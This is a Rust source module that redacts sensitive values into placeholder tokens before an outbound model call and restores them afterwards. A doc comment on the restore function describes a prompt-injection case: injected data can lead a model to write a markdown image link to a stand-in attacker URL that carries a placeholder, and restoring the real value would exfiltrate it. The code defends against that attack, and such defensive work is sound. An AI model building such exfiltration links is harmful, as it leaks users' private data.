//! Values out before the outbound call, values back in after it. The map lives in this struct for one call only.

use crate::detect::{self, Kind, Options, Span};

const OPEN: &str = "{{T3_REDACT_";
const CLOSE: &str = "}}";
/// More different values than this in one call is refused instead of processed slowly.
pub const MAX_VALUES: usize = 1000;
/// Shorter values ("5000") are redacted where they are detected but not searched for elsewhere.
const MIN_SEARCHED: usize = 6;

#[derive(Debug, PartialEq, Eq)]
pub enum RedactError {
    TooManyValues,
    /// The final check found a detected value in the outgoing text.
    Leak,
}

struct Entry {
    token: String,
    value: String,
    kind: Kind,
}

#[derive(Default)]
pub struct Redactor {
    entries: Vec<Entry>,
    counts: Vec<(Kind, u32)>,
}

pub struct Restored {
    pub text: String,
    /// Placeholders the model invented or damaged.
    pub unresolved: u32,
    /// Placeholders left in place because they stood inside a link.
    pub withheld: u32,
}

impl Redactor {
    /// Redacts all `texts` with one shared map, so the same value gets the same placeholder everywhere.
    pub fn redact(&mut self, texts: &[&str], opts: &Options) -> Result<Vec<String>, RedactError> {
        let mut spans: Vec<Vec<Span>> = texts.iter().map(|t| detect::detect(t, opts)).collect();
        self.spread(texts, &mut spans)?;
        let mut out = Vec::with_capacity(texts.len());
        for (text, spans) in texts.iter().zip(&spans) {
            let mut masked = String::with_capacity(text.len());
            let mut at = 0;
            for s in spans {
                masked.push_str(&text[at..s.start]);
                let token = self.token(&text[s.start..s.end], s.kind, texts)?;
                masked.push_str(&token);
                match self.counts.iter_mut().find(|(k, _)| *k == s.kind) {
                    Some((_, n)) => *n += 1,
                    None => self.counts.push((s.kind, 1)),
                }
                at = s.end;
            }
            masked.push_str(&text[at..]);
            out.push(masked);
        }
        self.counts.sort();
        if out.iter().any(|t| self.leaks(t)) {
            return Err(RedactError::Leak);
        }
        Ok(out)
    }

    /// A value found once is redacted wherever it appears, also where no detector would have recognised it.
    fn spread(&self, texts: &[&str], spans: &mut [Vec<Span>]) -> Result<(), RedactError> {
        let mut values: Vec<(&str, Kind)> = Vec::new();
        for (t, list) in texts.iter().zip(spans.iter()) {
            values.extend(list.iter().map(|s| (&t[s.start..s.end], s.kind)).filter(|(v, _)| v.len() >= MIN_SEARCHED));
        }
        values.sort();
        values.dedup_by_key(|(v, _)| *v);
        if values.len() > MAX_VALUES {
            return Err(RedactError::TooManyValues);
        }
        for (t, list) in texts.iter().zip(spans.iter_mut()) {
            for (v, kind) in &values {
                detect::occurrences(t.as_bytes(), v.as_bytes(), false, *kind, list);
            }
            *list = detect::merge(std::mem::take(list));
        }
        Ok(())
    }

    fn token(&mut self, value: &str, kind: Kind, texts: &[&str]) -> Result<String, RedactError> {
        if let Some(e) = self.entries.iter().find(|e| e.value == value && e.kind == kind) {
            return Ok(e.token.clone());
        }
        if self.entries.len() >= MAX_VALUES {
            return Err(RedactError::TooManyValues);
        }
        let mut n = 1 + self.entries.iter().filter(|e| e.kind == kind).count();
        let token = loop {
            let t = format!("{OPEN}{}_{n}{CLOSE}", kind.label());
            // a placeholder the caller typed stays what it is: plain text
            if !texts.iter().any(|x| x.contains(&t)) && !self.entries.iter().any(|e| e.token == t) {
                break t;
            }
            n += 1;
        };
        self.entries.push(Entry { token: token.clone(), value: value.to_string(), kind });
        Ok(token)
    }

    /// True when `text`, placeholders aside, contains a detected value.
    pub fn leaks(&self, text: &str) -> bool {
        pieces(text).any(|(plain, _)| self.entries.iter().any(|e| e.value.len() >= MIN_SEARCHED && plain.contains(&e.value)))
    }

    /// (type, count) only; safe to return and to store.
    pub fn summary(&self) -> Vec<(&'static str, u32)> {
        self.counts.iter().map(|(k, n)| (k.label(), *n)).collect()
    }

    pub fn total(&self) -> u32 {
        self.counts.iter().map(|(_, n)| n).sum()
    }

    /// Puts the values back in one pass, so a restored value is never read as a placeholder.
    ///
    /// A placeholder inside a link stays a placeholder: text in the data can talk a model into writing
    /// `![](https://attacker/?q=<placeholder>)`, and showing that with the real value would send it out.
    pub fn restore(&self, answer: &str) -> Restored {
        let mut r = Restored { text: String::with_capacity(answer.len()), unresolved: 0, withheld: 0 };
        for (plain, token) in pieces(answer) {
            r.text.push_str(plain);
            let Some((at, token)) = token else { continue };
            match self.entries.iter().find(|e| e.token == token) {
                Some(_) if in_link(answer, at, at + token.len()) => {
                    r.withheld += 1;
                    r.text.push_str(token);
                }
                Some(e) => r.text.push_str(&e.value),
                None => {
                    r.unresolved += 1;
                    r.text.push_str(token);
                }
            }
        }
        r
    }
}

fn in_link(text: &str, start: usize, end: usize) -> bool {
    let from = text[..start].rfind(char::is_whitespace).map_or(0, |i| i + 1);
    let to = text[end..].find(char::is_whitespace).map_or(text.len(), |i| end + i);
    let chunk = &text[from..to];
    chunk.contains("//") || chunk.contains("](") || chunk.to_ascii_lowercase().contains("www.")
}

/// Splits `text` into (plain text, following placeholder with its position).
fn pieces(text: &str) -> impl Iterator<Item = (&str, Option<(usize, &str)>)> {
    let mut at = Some(0);
    std::iter::from_fn(move || {
        let from = at?;
        let mut search = from;
        while let Some(p) = text[search..].find(OPEN) {
            let start = search + p;
            let body = start + OPEN.len();
            let len = text[body..].bytes().take_while(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || *c == b'_').count();
            if len > 0 && text[body + len..].starts_with(CLOSE) {
                let end = body + len + CLOSE.len();
                at = Some(end);
                return Some((&text[from..start], Some((start, &text[start..end]))));
            }
            search = body;
        }
        at = None;
        Some((&text[from..], None))
    })
}
